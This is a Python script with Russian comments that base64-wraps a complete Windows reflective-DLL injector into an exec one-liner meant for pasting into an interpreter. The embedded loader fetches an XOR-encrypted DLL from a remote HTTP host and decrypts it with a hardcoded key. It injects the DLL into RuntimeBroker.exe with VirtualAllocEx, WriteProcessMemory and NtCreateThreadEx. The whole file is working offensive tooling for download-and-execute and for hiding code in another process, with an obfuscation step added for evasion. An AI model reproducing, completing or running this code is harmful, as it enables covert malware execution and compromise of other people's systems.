import base64

# Твой исходный скрипт
source = '''
 import ctypes
import struct
import sys
import os
import math
import urllib.request
from ctypes import wintypes

kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
ntdll    = ctypes.WinDLL('ntdll',    use_last_error=True)

# --- НАСТРОЙКИ --------------------------------------------------------------
DLL_URL            = "http://192.168.0.104:8889/reflective.bin"  # <--- URL к ЗАШИФРОВАННОМУ файлу
TARGET_PROCESS     = "RuntimeBroker.exe"
XOR_KEY            = b"Sup3rS3cr3tK3y_2024!@#$%^&*()"        # <--- ДОЛЖЕН СОВПАДАТЬ С КРИПТОРОМ

PROCESS_ALL_ACCESS = 0x1F0FFF
MEM_COMMIT         = 0x1000
MEM_RESERVE        = 0x2000
PAGE_READWRITE     = 0x04
PAGE_EXECUTE_READ  = 0x20
# PAGE_EXECUTE_READWRITE = 0x40
INFINITE           = 0xFFFFFFFF
TH32CS_SNAPPROCESS = 0x00000002
THREAD_ALL_ACCESS  = 0x1FFFFF

SIZE_T = ctypes.c_size_t
NTSTATUS = ctypes.c_long
def NT_SUCCESS(status): return status >= 0


# --- Расшифровка XOR --------------------------------------------------------
def xor_crypt(data: bytes, key: bytes) -> bytes:
    key_len = len(key)
    return bytes(data[i] ^ key[i % key_len] for i in range(len(data)))


# --- Скачивание по HTTP -----------------------------------------------------
def download_data(url: str) -> bytes:
    print(f"[*] Скачивание: {url}")
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=30) as response:
            data = response.read()
        print(f"[+] Скачано {len(data)} байт")
        return data
    except Exception as e:
        print(f"[-] Ошибка скачивания: {e}")
        sys.exit(1)


# --- Поиск PID ---
class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [("dwSize", wintypes.DWORD), ("cntUsage", wintypes.DWORD),
                ("th32ProcessID", wintypes.DWORD), ("th32DefaultHeapID", ctypes.c_void_p),
                ("th32ModuleID", wintypes.DWORD), ("cntThreads", wintypes.DWORD),
                ("th32ParentProcessID", wintypes.DWORD), ("pcPriClassBase", wintypes.LONG),
                ("dwFlags", wintypes.DWORD), ("szExeFile", ctypes.c_char * 260)]

def find_process_pid(name: str) -> int:
    kernel32.CreateToolhelp32Snapshot.restype = wintypes.HANDLE
    kernel32.CreateToolhelp32Snapshot.argtypes = [wintypes.DWORD, wintypes.DWORD]
    snapshot = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    if snapshot == wintypes.HANDLE(-1).value: return 0
    
    entry = PROCESSENTRY32()
    entry.dwSize = ctypes.sizeof(PROCESSENTRY32)
    found_pid = 0
    
    if kernel32.Process32First(snapshot, ctypes.byref(entry)):
        while True:
            if entry.szExeFile.decode(errors='ignore').lower() == name.lower():
                found_pid = entry.th32ProcessID
                break
            if not kernel32.Process32Next(snapshot, ctypes.byref(entry)): break
    kernel32.CloseHandle(snapshot)
    return found_pid


# --- Разбор PE --------------------------------------------------------------
def get_reflective_loader_rva(dll: bytes) -> int:
    if len(dll) < 0x40: return 0
    e_lfanew = struct.unpack_from('<I', dll, 0x3C)[0]
    if struct.unpack_from('<I', dll, e_lfanew)[0] != 0x00004550: return 0

    opt_off = e_lfanew + 24
    is64 = struct.unpack_from('<H', dll, opt_off)[0] == 0x20B
    dd_off = opt_off + (112 if is64 else 96)

    export_rva = struct.unpack_from('<I', dll, dd_off)[0]
    if export_rva == 0: return 0

    num_sections = struct.unpack_from('<H', dll, e_lfanew + 6)[0]
    size_of_opt  = struct.unpack_from('<H', dll, e_lfanew + 20)[0]
    sect_off     = e_lfanew + 24 + size_of_opt

    def rva_to_off(rva):
        for i in range(num_sections):
            s = sect_off + i * 40
            va, vsz, rsz, rptr = struct.unpack_from('<I', dll, s+12)[0], struct.unpack_from('<I', dll, s+8)[0], struct.unpack_from('<I', dll, s+16)[0], struct.unpack_from('<I', dll, s+20)[0]
            if va <= rva < va + max(vsz, rsz): return rva - va + rptr
        return 0

    exp_off = rva_to_off(export_rva)
    if not exp_off: return 0

    num_names = struct.unpack_from('<I', dll, exp_off + 24)[0]
    addr_funcs, addr_names, addr_ords = struct.unpack_from('<I', dll, exp_off + 28)[0], struct.unpack_from('<I', dll, exp_off + 32)[0], struct.unpack_from('<I', dll, exp_off + 36)[0]
    names_off, funcs_off, ords_off = rva_to_off(addr_names), rva_to_off(addr_funcs), rva_to_off(addr_ords)

    for i in range(num_names):
        name_rva = struct.unpack_from('<I', dll, names_off + i * 4)[0]
        name_off = rva_to_off(name_rva)
        if dll[name_off:dll.find(b'\x00', name_off)] == b'ReflectiveLoader':
            ordinal = struct.unpack_from('<H', dll, ords_off + i * 2)[0]
            return struct.unpack_from('<I', dll, funcs_off + ordinal * 4)[0]
    return 0


def rva_to_file_offset(dll_bytes: bytes, rva: int) -> int:
    if len(dll_bytes) < 0x40: return 0
    e_lfanew = struct.unpack_from('<I', dll_bytes, 0x3C)[0]
    num_sections = struct.unpack_from('<H', dll_bytes, e_lfanew + 6)[0]
    size_of_opt  = struct.unpack_from('<H', dll_bytes, e_lfanew + 20)[0]
    sect_off     = e_lfanew + 24 + size_of_opt

    for i in range(num_sections):
        s = sect_off + i * 40
        va   = struct.unpack_from('<I', dll_bytes, s + 12)[0]
        vsz  = struct.unpack_from('<I', dll_bytes, s +  8)[0]
        rsz  = struct.unpack_from('<I', dll_bytes, s + 16)[0]
        rptr = struct.unpack_from('<I', dll_bytes, s + 20)[0]
        if va <= rva < va + max(vsz, rsz):
            return rva - va + rptr
    return 0


# --- Основная функция -------------------------------------------------------
def load_library_r(dll_bytes: bytes, target_pid: int):
    if not dll_bytes: return None, 0

    kernel32.OpenProcess.restype = wintypes.HANDLE
    kernel32.OpenProcess.argtypes = [wintypes.DWORD, wintypes.BOOL, wintypes.DWORD]
    
    kernel32.VirtualAllocEx.restype = ctypes.c_void_p
    kernel32.VirtualAllocEx.argtypes = [wintypes.HANDLE, ctypes.c_void_p, SIZE_T, wintypes.DWORD, wintypes.DWORD]
    
    kernel32.WriteProcessMemory.restype = wintypes.BOOL
    kernel32.WriteProcessMemory.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.c_void_p, SIZE_T, ctypes.POINTER(SIZE_T)]
    
    kernel32.VirtualProtectEx.restype = wintypes.BOOL
    kernel32.VirtualProtectEx.argtypes = [wintypes.HANDLE, ctypes.c_void_p, SIZE_T, wintypes.DWORD, ctypes.POINTER(wintypes.DWORD)]

    h_process = kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, target_pid)
    if not h_process:
        print(f"[-] OpenProcess failed: {ctypes.get_last_error()}")
        return None, 0

    try:
        aligned_size = math.ceil(len(dll_bytes) / 0x1000) * 0x1000
        p_remote = kernel32.VirtualAllocEx(h_process, None, aligned_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)
        if not p_remote:
            print(f"[-] VirtualAllocEx failed: {ctypes.get_last_error()}")
            return None, 0
            
        buf = (ctypes.c_char * len(dll_bytes)).from_buffer_copy(dll_bytes)
        written = SIZE_T(0)
        if not kernel32.WriteProcessMemory(h_process, p_remote, buf, len(dll_bytes), ctypes.byref(written)):
            print(f"[-] WriteProcessMemory failed: {ctypes.get_last_error()}")
            return None, 0
            
        print(f"[*] DLL записана по адресу: {hex(p_remote)}")

        old_protect = wintypes.DWORD(0)
        if not kernel32.VirtualProtectEx(h_process, p_remote, aligned_size, PAGE_EXECUTE_READ, ctypes.byref(old_protect)):
            print(f"[-] VirtualProtectEx failed: {ctypes.get_last_error()}")
            return None, 0

        reflective_rva = get_reflective_loader_rva(dll_bytes)
        if reflective_rva == 0:
            print("[-] ReflectiveLoader export not found")
            return None, 0
            
        reflective_file_offset = rva_to_file_offset(dll_bytes, reflective_rva)
        p_reflective = p_remote + reflective_file_offset

        print(f"[*] ReflectiveLoader RVA: {hex(reflective_rva)}")
        print(f"[*] ReflectiveLoader File Offset: {hex(reflective_file_offset)}")
        print(f"[*] Запуск потока на адресе: {hex(p_reflective)}")

        ntdll.NtCreateThreadEx.restype = NTSTATUS
        ntdll.NtCreateThreadEx.argtypes = [
            ctypes.POINTER(wintypes.HANDLE), wintypes.ULONG, ctypes.c_void_p,
            wintypes.HANDLE, ctypes.c_void_p, ctypes.c_void_p,
            wintypes.ULONG, ctypes.c_size_t, ctypes.c_size_t, ctypes.c_size_t, ctypes.c_void_p
        ]

        h_thread = wintypes.HANDLE(0)
        
        status = ntdll.NtCreateThreadEx(
            ctypes.byref(h_thread), wintypes.ULONG(THREAD_ALL_ACCESS), None,
            h_process, ctypes.c_void_p(p_reflective), 
            None,
            wintypes.ULONG(0), ctypes.c_size_t(0), ctypes.c_size_t(0), ctypes.c_size_t(0), None
        )

        if not NT_SUCCESS(status) or not h_thread:
            print(f"[-] NtCreateThreadEx failed: 0x{status & 0xFFFFFFFF:08X}")
            return None, 0

        kernel32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
        kernel32.WaitForSingleObject(h_thread, INFINITE)
        
        kernel32.GetExitCodeThread.argtypes = [wintypes.HANDLE, ctypes.POINTER(wintypes.DWORD)]
        ec = wintypes.DWORD(0)
        kernel32.GetExitCodeThread(h_thread, ctypes.byref(ec))
        kernel32.CloseHandle(h_thread)

        if ec.value == 0xC0000005:
            print("[-] ОШИБКА: Access Violation (0xC0000005)")
        elif ec.value != 0:
            print(f"[+] Поток завершился с кодом: 0x{ec.value:X} (вероятно, база загруженной DLL)")
        else:
            print("[-] Поток завершился с кодом 0 (DllMain вернул FALSE)")

        return ec.value, ec.value
    finally:
        kernel32.CloseHandle(h_process)


# --- CLI --------------------------------------------------------------------
if __name__ == "__main__":
    # 1. Скачиваем зашифрованный файл
    enc_data = download_data(DLL_URL)

    # 2. Расшифровываем
    print(f"[*] Расшифровка XOR (ключ: {XOR_KEY.decode(errors='ignore')})")
    dll_data = xor_crypt(enc_data, XOR_KEY)

    # 3. Проверяем сигнатуру MZ
    if dll_data[:2] != b'MZ':
        print("[-] После расшифровки нет сигнатуры MZ. Проверь ключ!")
        sys.exit(1)

    # 4. Ищем процесс
    target_pid = find_process_pid(TARGET_PROCESS)
    if not target_pid:
        print(f"[-] Процесс {TARGET_PROCESS} не найден")
        sys.exit(1)
        
    print(f"[*] Найден PID: {target_pid}")

    # 5. Инъекция
    load_library_r(dll_data, target_pid)
 
'''

# 1. Кодируем в base64
encoded_bytes = base64.b64encode(source.encode('utf-8'))
encoded_str = encoded_bytes.decode('utf-8')

# 2. Формируем строку с compile и exec
payload_command = f"import base64; decoded = base64.b64decode('{encoded_str}').decode('utf-8'); compile(decoded, '<test>', 'exec'); exec(decoded)"

print("--- ГОТОВАЯ СТРОКА ДЛЯ ИНТЕРПРЕТАТОРА ---")
print(payload_command)
